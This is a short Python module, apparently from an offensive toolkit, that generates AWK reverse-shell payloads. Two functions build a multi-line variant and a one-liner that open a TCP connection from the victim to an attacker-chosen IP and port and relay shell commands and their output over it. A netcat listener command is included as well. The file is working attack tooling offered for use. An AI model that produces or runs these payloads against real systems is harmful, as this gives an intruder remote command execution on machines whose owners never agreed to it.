"""
AWK reverse shell generator.
Uses AWK's /inet/tcp special file for network connections.
Author: Muhammad Shaban
"""


def generate(ip: str, port: int) -> dict:
    """Generate AWK reverse shell payloads.

    AWK is often overlooked but is available on most Linux systems.
    It uses the /inet/tcp pseudo-file for TCP connections.

    Args:
        ip: Attacker IP address
        port: Listener port

    Returns:
        dict: Mapping of variant names to payload strings
    """
    return {
        "awk_shell": (
            f"awk 'BEGIN {{"
            f"s = \"/inet/tcp/0/{ip}/{port}\"; "
            f"while(42) {{ "
            f"do{{ printf \"shell> \" |& s; s |& getline c; "
            f"if(c){{ "
            f"while ((c |& getline) > 0) print $0 |& s; "
            f"close(c); "
            f"}} "
            f"}} while(c != \"exit\") "
            f"close(s); "
            f"}}}}' /dev/null"
        ),
        "awk_one_liner": (
            f"awk 'BEGIN{{s=\"/inet/tcp/0/{ip}/{port}\";"
            f"while(42){{do{{printf\"$ \"|& s;s|&getline c;"
            f"if(c){{while((c|&getline)>0)print$0|&s;close(c)}}}}"
            f"while(c!=\"exit\")close(s)}}}}' /dev/null"
        ),
    }


def get_listener() -> str:
    """Get the listener command for AWK shells."""
    return "nc -lvnp {port}"